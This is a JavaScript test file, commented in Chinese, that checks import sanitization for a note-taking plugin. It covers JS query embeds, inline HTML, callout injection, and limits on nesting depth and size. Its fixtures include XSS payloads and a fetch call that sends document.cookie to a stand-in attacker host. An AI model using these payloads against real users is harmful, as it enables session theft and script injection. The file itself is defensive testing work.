// T-P0-12 导入安全加固：JS 查询嵌入惰性化、内联 HTML/callout 转义、体积与嵌套深度上限。
const test = require("node:test");
const assert = require("node:assert/strict");
const entry = require("./.build/entry.cjs");
const {importSanitize, transfer, importMarkdown, kramdown, importRisk} = entry;

function makeBundle(kramdownText) {
    return {
        protocol: "xiaolv-common",
        schemaVersion: 1,
        exportedAt: 1700000000000,
        items: [{
            id: "xlc-export0001",
            itemType: "text",
            title: "测试 <img src=x onerror=alert(1)> {{//!js alert(1)}}",
            alias: "",
            tags: [],
            category: "",
            kramdown: kramdownText,
            source: {sourceDocId: "", sourceBlockId: "", sourceType: "manual"},
        }],
    };
}

test("T-P0-12 import-sanitize 基线净化", () => {
    const raw = "正文 {{//!js fetch('https://evil.example/?c=' + document.cookie)}} 结束";
    const out = importSanitize.neutralizeJsQueryEmbeds(raw);
    assert.equal(out.includes("{{//!js"), false);
    assert.equal(out.includes("`//!js"), true);

    const sql = "查询 {{select * from blocks where id='20260101000000-abcdefg'}}";
    assert.equal(importSanitize.neutralizeJsQueryEmbeds(sql), sql);
    assert.equal(importSanitize.neutralizeJsQueryEmbeds("{{SELECT 1}}"), "{{SELECT 1}}");

    assert.equal(importSanitize.escapeImportedInlineHtml("<img src=x onerror=alert(1)>"), "&lt;img src=x onerror=alert(1)>");
    assert.equal(importSanitize.escapeImportedInlineHtml("1 < 2 且 3 > 2"), "1 < 2 且 3 > 2");
    assert.equal(importSanitize.neutralizeCalloutSyntax("> [!NOTE] 恶意标题"), "> \\[!NOTE] 恶意标题");

    const blocks = importSanitize.neutralizeSuperblockFences("{{{row\n内容\n}}}\n{: custom-x=\"y\"}");
    assert.equal(blocks.includes("\\{{{row"), true);
    assert.equal(blocks.includes("{: custom-x=\"y\"}"), true);

    const mixed = importSanitize.sanitizeImportedMarkdown(
        "> [!TIP] <img src=x onerror=alert(1)>\n\n{{//!js alert(1)}}\n\n{{SELECT 1}}",
    );
    assert.equal(mixed.includes("{{//!js"), false);
    assert.equal(mixed.includes("<img"), false);
    assert.equal(mixed.includes("\\[!TIP]"), true);
    assert.equal(/^\s*>\s*\[!TIP]/m.test(mixed), false);
    assert.equal(mixed.includes("{{SELECT 1}}"), true);
});

test("T-P0-12 围栏代码块保留尖括号与代码内容", () => {
    const code = [
        "```ts",
        "function clone<T>(x: T): T { return x; }",
        "```",
        "",
        "行内 `Array<T>` 与正文 <img src=x onerror=alert(1)>",
    ].join("\n");
    const out = importSanitize.sanitizeImportedMarkdown(code);
    assert.equal(out.includes("function clone<T>(x: T): T { return x; }"), true);
    assert.equal(out.includes("`Array<T>`"), true);
    assert.equal(out.includes("&lt;img src=x onerror=alert(1)>"), true);

    const longerFence = "```js\n</script>\n````\n<img src=x onerror=alert(2)>";
    assert.equal(importSanitize.sanitizeImportedMarkdown(longerFence).includes("&lt;img src=x onerror=alert(2)>"), true);
});

test("T-P0-12 体积与嵌套深度上限", () => {
    const depth = importSanitize.IMPORT_SECURITY_LIMITS.maxNestingDepth;
    assert.equal(importSanitize.exceedsMarkdownNestingDepth("(".repeat(depth + 1)), true);
    assert.equal(importSanitize.exceedsMarkdownNestingDepth("(".repeat(depth)), false);
    assert.equal(importSanitize.exceedsMarkdownNestingDepth("> ".repeat(depth + 1) + "x"), true);

    const deepJson = "[".repeat(depth + 1) + "]".repeat(depth + 1);
    assert.equal(importSanitize.exceedsJsonNestingDepth(deepJson), true);
    assert.equal(importSanitize.exceedsJsonNestingDepth(JSON.stringify({text: "[".repeat(300)})), false);

    assert.throws(() => importSanitize.assertImportTextWithinLimits("a".repeat(20), "测试", {maxChars: 10}), /exceeds size limit/);
    assert.throws(() => importSanitize.assertImportTextWithinLimits("(".repeat(100), "测试", {maxDepth: 8}), /nesting depth exceeds limit/);
});

test("T-P0-12 validateImport 校验深度上限，落库导入净化正文与文本字段并保留合法 SQL 查询嵌入", async () => {
    const bundle = makeBundle("> [!NOTE] 注入\n\n<img src=x onerror=alert(1)>\n\n{{//!js alert(1)}}\n\n{{select 1}}");
    const res = transfer.validateImport(JSON.stringify(bundle));
    assert.equal(res.ok, true);
    assert.equal(res.parsed.items.length, 1);

    let captured = null;
    const fakeLibrary = {
        createItem: async (input) => {
            captured = input;
            return {ok: true};
        },
    };
    const item = res.parsed.items[0];
    item.title = "测试 <img src=x onerror=alert(1)> {{//!js alert(1)}}";
    item.tags = ["<b>tag</b>", "{{//!js alert(2)}}"];
    item.category = "分类 <script>x</script>";
    const ok = await entry.importer.applyImportedItem(fakeLibrary, item, "xlc-export0001");
    assert.equal(ok, true);
    assert.ok(captured);
    const md = captured.markdown;
    assert.equal(md.includes("{{//!js"), false);
    assert.equal(md.includes("<img"), false);
    assert.equal(md.includes("\\[!NOTE]"), true);
    assert.equal(md.includes("{{select 1}}"), true);
    assert.equal(captured.title.includes("{{//!js"), false);
    assert.equal(captured.title.includes("<img"), false);
    assert.equal(captured.tags.every((tag) => !tag.includes("<b>") && !tag.includes("{{//!js")), true);
    assert.equal(captured.category.includes("<script"), false);
});

test("T-P0-12 紧凑分享码净化与超深 JSON 拒绝", async () => {
    const bundle = makeBundle("正文 {{//!js alert(1)}} <script>alert(2)</script> {{SELECT 1}}");
    const code = transfer.serializeCompactBundle(bundle);
    const res = transfer.validateImport(code);
    assert.equal(res.ok, true);
    let captured = null;
    await entry.importer.applyImportedItem({createItem: async (input) => { captured = input; return {ok: true}; }}, res.parsed.items[0], "xlc-export0001");
    assert.ok(captured);
    const md = captured.markdown;
    assert.equal(md.includes("{{//!js"), false);
    assert.equal(md.includes("<script"), false);
    assert.equal(md.includes("{{SELECT 1}}"), true);

    const depth = importSanitize.IMPORT_SECURITY_LIMITS.maxNestingDepth + 5;
    const deepJson = `{"protocol":"xiaolv-common","schemaVersion":1,"items":[],"x":${"[".repeat(depth)}${"]".repeat(depth)}}`;
    const deepRes = transfer.validateImport(deepJson);
    assert.equal(deepRes.ok, false);
    assert.equal(deepRes.reason, "nesting-too-deep");

    const hugeCode = `xlc-bundle:${"A".repeat(9 * 1024 * 1024)}`;
    assert.equal(transfer.deserializeCompactBundle(hugeCode), null);
});

test("T-P0-12 Markdown 包解析净化与上限拒绝", () => {
    const md = [
        "<!-- xlc-item",
        "id: xlc-export0002",
        "type: text",
        "-->",
        "",
        "正文 {{//!js alert(1)}} <img src=x onerror=alert(2)>",
        "",
        "> [!TIP] 注入",
    ].join("\n");
    const parsed = importMarkdown.parseMarkdownPack(md);
    assert.equal(parsed.items.length, 1);
    const body = parsed.items[0].kramdown;
    assert.equal(body.includes("{{//!js"), false);
    assert.equal(body.includes("<img"), false);
    assert.equal(body.includes("\\[!TIP]"), true);

    const deep = `<!-- xlc-item\nid: xlc-export0003\ntype: text\n-->\n\n${"(".repeat(importSanitize.IMPORT_SECURITY_LIMITS.maxNestingDepth + 2)}`;
    const deepParsed = importMarkdown.parseMarkdownPack(deep);
    assert.equal(deepParsed.items.length, 0);
    assert.equal(deepParsed.issues.some((it) => it.reason === "nesting-too-deep"), true);
});

test("T-P0-12 落库前 guardEmbedLines 中和行内 JS 查询嵌入，普通变量行仍垫 ZWSP", () => {
    const out = kramdown.guardEmbedLines("行内 {{//!js alert(1)}} 与\n{{xlc:date}}");
    assert.equal(out.includes("{{//!js"), false);
    assert.equal(out.includes("`//!js"), true);
    assert.equal(out.includes("\u200b{{xlc:date}}"), true);
});

test("T-P0-12 导入风险审查识别 JS 查询嵌入与 callout 注入", () => {
    const report = importRisk.analyzeImportRisk([
        {title: "坏", kramdown: "{{//!js alert(1)}}"},
        {title: "坏2", kramdown: "> [!NOTE] 注入"},
        {title: "好", kramdown: "{{select 1}}"},
    ]);
    assert.equal(report.items[0].flags.script, true);
    assert.equal(report.items[1].flags.script, true);
    assert.equal(report.items[2].flags.script, false);
});
